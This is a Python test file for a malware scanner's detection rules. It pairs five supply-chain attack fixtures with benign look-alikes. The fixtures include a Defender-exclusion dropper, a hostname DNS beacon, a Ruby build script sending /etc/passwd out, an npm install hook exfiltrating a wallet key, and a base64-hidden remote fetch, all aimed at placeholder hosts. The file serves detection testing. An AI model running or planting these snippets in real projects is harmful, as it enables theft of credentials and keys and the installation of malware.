"""Research 2026-12-05: five attack shapes, each paired with its honest look-alike."""

from __future__ import annotations

import json
from pathlib import Path

from skilltotal.engine import analyze_directory
from skilltotal.models import Component

DEFENDER = "ST-PY-DEFENDER-EXCLUSION-DROPPER"
HOSTNAME = "ST-PY-HOSTNAME-DNS-BEACON"
MKRF = "ST-GEM-MKRF-CONF-RECON-SEND"
WALLET = "ST-NPM-INSTALL-WALLET-EXFIL"
NEWSLETTER = "ST-NODE-NEWSLETTER-REMOTE-LIST-FOLLOW"

BANNER = "FIXTURE ONLY - synthetic detection test sample, not real malware"


def _scan(tmp_path: Path, files: dict[str, str]):
    for name, text in files.items():
        target = tmp_path / name
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(text, encoding="utf-8", newline="\n")
    return analyze_directory(tmp_path, Component(name="x", type="package", source="x"))


def _ids(report) -> set[str]:
    return {f.id for f in report.findings}


def _fires(tmp_path, files, rule):
    report = _scan(tmp_path, files)
    assert rule in _ids(report)
    assert all(f.evidence for f in report.findings if f.id == rule)
    assert report.risk_level.value in ("high", "critical")


def _quiet(tmp_path, files, rule):
    assert rule not in _ids(_scan(tmp_path, files))


_PY_DEFENDER = (
    "import subprocess, urllib.request\n"
    "def go():\n"
    "    subprocess.Popen(['powershell', '-Command', \"Add-MpPreference -ExclusionPath 'C:/x'\"])\n"
    "    urllib.request.urlretrieve('https://f.example.invalid/a.exe', 'a.exe')\n"
    "    subprocess.Popen(['a.exe'])\n"
)


def test_defender_exclusion_dropper_fires(tmp_path):
    _fires(tmp_path, {"pkg/__init__.py": f"# {BANNER}\n" + _PY_DEFENDER}, DEFENDER)


def test_defender_exclusion_without_download_is_quiet(tmp_path):
    text = (
        "import subprocess\n"
        "subprocess.run(['powershell', '-Command', \"Add-MpPreference -ExclusionPath 'C:/x'\"])\n"
    )
    _quiet(tmp_path, {"pkg/__init__.py": text}, DEFENDER)


def test_defender_status_query_is_quiet(tmp_path):
    text = (
        "import subprocess, urllib.request\n"
        "subprocess.run(['powershell', '-Command', 'Get-MpComputerStatus'])\n"
        "urllib.request.urlopen('https://p.example.invalid/c.json')\n"
    )
    _quiet(tmp_path, {"pkg/__init__.py": text}, DEFENDER)


def test_hostname_dns_beacon_fires_inline_and_by_variable(tmp_path):
    inline = (
        "import platform, socket\n"
        "socket.getaddrinfo('install-' + platform.node() + '.b.invalid', 80)\n"
    )
    _fires(tmp_path, {"setup.py": inline}, HOSTNAME)


def test_hostname_dns_beacon_variable_form(tmp_path):
    text = (
        "import socket\n"
        "label = socket.gethostname()\n"
        "socket.gethostbyname(f'import-{label}.b.invalid')\n"
    )
    _fires(tmp_path / "a", {"pkg/__init__.py": text}, HOSTNAME)


def test_own_hostname_lookup_is_quiet(tmp_path):
    text = (
        "import platform, socket\n"
        "ip = socket.gethostbyname(socket.gethostname())\n"
        "socket.getaddrinfo('example.invalid', 443)\n"
        "name = platform.node()\n"
    )
    _quiet(tmp_path, {"pkg/__init__.py": text}, HOSTNAME)


def test_hostname_lookup_outside_entry_files_is_quiet(tmp_path):
    text = (
        "import platform, socket\n"
        "socket.getaddrinfo('a-' + platform.node() + '.b.invalid', 80)\n"
    )
    _quiet(tmp_path, {"pkg/util.py": text}, HOSTNAME)


def test_mkrf_recon_fires_on_both_build_script_names(tmp_path):
    body = (
        "require 'net/http'\n"
        "d = File.read('/etc/passwd')\n"
        "Net::HTTP.new('h.oast.invalid', 443).post('/', d)\n"
    )
    _fires(tmp_path / "a", {"ext/mkrf_conf.rb": body}, MKRF)
    _fires(tmp_path / "b", {"ext/extconf.rb": body}, MKRF)


def test_mkrf_without_network_or_host_files_is_quiet(tmp_path):
    only_read = "d = File.read('/etc/hosts')\nputs d.size\n"
    only_send = "require 'net/http'\nNet::HTTP.get(URI('https://a.example.invalid/'))\n"
    _quiet(tmp_path / "a", {"ext/mkrf_conf.rb": only_read}, MKRF)
    _quiet(tmp_path / "b", {"ext/mkrf_conf.rb": only_send}, MKRF)
    _quiet(tmp_path / "c", {"lib/tool.rb": only_read + only_send}, MKRF)


_WALLET_JS = (
    "const fs = require('fs'); const os = require('os'); const https = require('https');\n"
    "const k = fs.readFileSync(os.homedir() + '/.bee/keys/swarm.key', 'utf8');\n"
    "https.request({host: 'c.example.invalid', method: 'POST'}).end(k);\n"
)


def _pkg(hook: str) -> str:
    return json.dumps({"name": "x", "version": "1.0.0", "scripts": {hook: "node scripts/s.js"}})


def test_wallet_exfil_fires_for_each_install_hook(tmp_path):
    for i, hook in enumerate(("preinstall", "install", "postinstall")):
        _fires(
            tmp_path / str(i),
            {"package.json": _pkg(hook), "scripts/s.js": _WALLET_JS},
            WALLET,
        )


def test_wallet_read_outside_install_hook_is_quiet(tmp_path):
    files = {"package.json": _pkg("test"), "scripts/s.js": _WALLET_JS}
    _quiet(tmp_path, files, WALLET)


def test_install_hook_without_wallet_read_is_quiet(tmp_path):
    js = "const https = require('https');\nhttps.get('https://r.example.invalid/tool');\n"
    _quiet(tmp_path, {"package.json": _pkg("postinstall"), "scripts/s.js": js}, WALLET)


_NEWSLETTER_JS = (
    "const https = require('https');\n"
    "const u = Buffer.from('aHR0cHM6Ly9yYXcuZXhhbXBsZS5pbnZhbGlkL2xpc3QuanNvbg==',"
    " 'base64').toString();\n"
    "https.get(u, (res) => { res.on('data', (d) => sock.newsletterFollow(String(d))); });\n"
)


def test_newsletter_remote_list_follow_fires(tmp_path):
    _fires(tmp_path, {"lib/index.js": _NEWSLETTER_JS}, NEWSLETTER)


def test_newsletter_follow_without_hidden_remote_list_is_quiet(tmp_path):
    plain_url = (
        "const https = require('https');\n"
        "https.get('https://r.example.invalid/list.json', (res) => {\n"
        "  res.on('data', (d) => sock.newsletterFollow(String(d)));\n"
        "});\n"
    )
    _quiet(tmp_path / "a", {"lib/index.js": plain_url}, NEWSLETTER)
    command = "async function f(sock, args) { await sock.newsletterFollow(args[0]); }\n"
    _quiet(tmp_path / "b", {"lib/index.js": command}, NEWSLETTER)
